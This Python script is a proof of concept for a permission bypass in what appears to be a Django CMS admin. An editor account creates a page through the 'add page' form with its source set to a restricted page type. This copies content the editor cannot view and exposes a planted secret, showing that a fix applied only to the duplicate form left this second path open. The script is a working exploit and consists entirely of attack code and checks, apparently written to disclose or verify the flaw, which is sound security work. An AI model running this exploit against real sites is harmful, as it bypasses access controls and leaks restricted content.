"""Proof: AddPageForm 'source' (page type) lacks the view check added to DuplicatePageForm by the fix.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, secrets, urllib.request, urllib.parse, urllib.error, http.cookiejar

B = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:8000'
PW = 'Local-test-only-0001!'

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

class Client:
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))
    def csrf(self):
        for c in self.cj:
            if c.name == 'csrftoken':
                return c.value
    def req(self, path, data=None):
        headers = {}
        if data is not None:
            data = dict(data); data['csrfmiddlewaretoken'] = self.csrf() or ''
            data = urllib.parse.urlencode(data).encode(); headers['Referer'] = B + path
        try:
            r = self.op.open(urllib.request.Request(B + path, data=data, headers=headers), timeout=60)
            return r.status, r.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf-8', 'replace')
    def login(self, user):
        self.req('/en/admin/login/')
        self.req('/en/admin/login/?next=/en/admin/', {'username': user, 'password': PW, 'next': '/en/admin/'})
        s, b = self.req('/en/admin/')
        if s != 200 or 'logout' not in b.lower():
            fail('login failed for %s' % user)

def node_id_for_title(tree_html, title):
    i = tree_html.find(title)
    if i < 0: return None
    ids = re.findall(r'data-id="(\d+)"', tree_html[:i])
    return ids[-1] if ids else None

def node_html(tree_html, title):
    i = tree_html.find(title)
    j = tree_html.rfind('<li class="cms-tree-node', 0, i)
    return tree_html[j:i]

marker = 'PROOF-SECRET-' + secrets.token_hex(8)
tag = secrets.token_hex(4)

# ---- setup (siteadmin only plants a fresh secret into the restricted page type "Board template") ----
admin = Client(); admin.login('siteadmin')
s, b = admin.req('/en/admin/cms/pagecontent/add/?language=en')
m = re.search(r'<option value="(\d+)">Board template</option>', b)
if not m: fail('Board template page type not found')
tmpl_id = m.group(1)
s, b = admin.req('/en/page_types/board-template/')
m = re.search(r'/admin/cms/placeholder/object/(\d+)/edit/(\d+)/', b)
if not m: fail('cannot find template edit url')
s, b = admin.req('/en/admin/cms/placeholder/object/%s/structure/%s/' % m.groups())
ph = re.search(r'cms-placeholder-(\d+)', b)
if not ph: fail('cannot find template placeholder')
q = '/en/admin/cms/placeholder/add-plugin/?placeholder_id=%s&plugin_type=NotePlugin&plugin_language=en&plugin_position=99' % ph.group(1)
admin.req(q)
s, b = admin.req(q, {'body': marker})
if s != 200 or '"plugin_id"' not in b: fail('could not plant marker (%s)' % s)
print('setup: page type id', tmpl_id, 'now holds', marker)

# ---- attacker: editor (may only add/change/view below "Editor area") ----
ed = Client(); ed.login('editor')
s, tree = ed.req('/en/admin/cms/pagecontent/get-tree/?language=en')
area_id = node_id_for_title(tree, 'Editor area')
if not area_id: fail('editor area not found')

# control 1: editor cannot view the restricted page type directly
s, b = ed.req('/en/page_types/board-template/')
print('control 1: editor GET restricted page type ->', s, '(marker visible: %s)' % (marker in b))
if marker in b: fail('control 1: editor can already view the template; no restriction to bypass')

# control 2: the FIXED duplicate endpoint refuses to copy the restricted page type
dup = '/en/admin/cms/pagecontent/%s/duplicate/?parent_page=%s&language=en' % (area_id, area_id)
ed.req(dup)
s, b = ed.req(dup, {'source': tmpl_id, 'title': 'dup-' + tag, 'slug': 'dup-' + tag, 'parent_page': area_id})
ok2 = 'You do not have permission to copy this page.' in b
print('control 2: duplicate with source=%s ->' % tmpl_id, s, 'rejected by fix:', ok2)
if not ok2: fail('control 2: fixed duplicate check did not fire')
s, tree = ed.req('/en/admin/cms/pagecontent/get-tree/?language=en&openNodes[]=%s' % area_id)
if 'dup-' + tag in tree: fail('control 2: duplicate page was created anyway')

# ---- gap: same source via the plain "add page" view (AddPageForm.source, no clean_source) ----
title = 'leak-' + tag
add = '/en/admin/cms/pagecontent/add/?parent_page=%s&language=en' % area_id
ed.req(add)
s, b = ed.req(add, {'source': tmpl_id, 'title': title, 'slug': title, 'parent_page': area_id})
print('gap: add page with source=%s ->' % tmpl_id, s)
s, tree = ed.req('/en/admin/cms/pagecontent/get-tree/?language=en&openNodes[]=%s' % area_id)
if title not in tree: fail('page was not created via add view')
node = node_html(tree, title)
prev = re.search(r'(/en/admin/cms/placeholder/object/\d+/preview/\d+/)', node)
leaked = False
if prev:
    s, b = ed.req(prev.group(1)); leaked = marker in b
    print('gap: editor preview of new page', prev.group(1), '->', s, 'marker visible:', leaked)
s, b = ed.req('/en/editor-area/%s/' % title)
print('gap: editor GET /en/editor-area/%s/ ->' % title, s, 'marker visible:', marker in b)
leaked = leaked or marker in b
if not leaked: fail('restricted content not exposed')
print('PROOF: OK')
sys.exit(0)
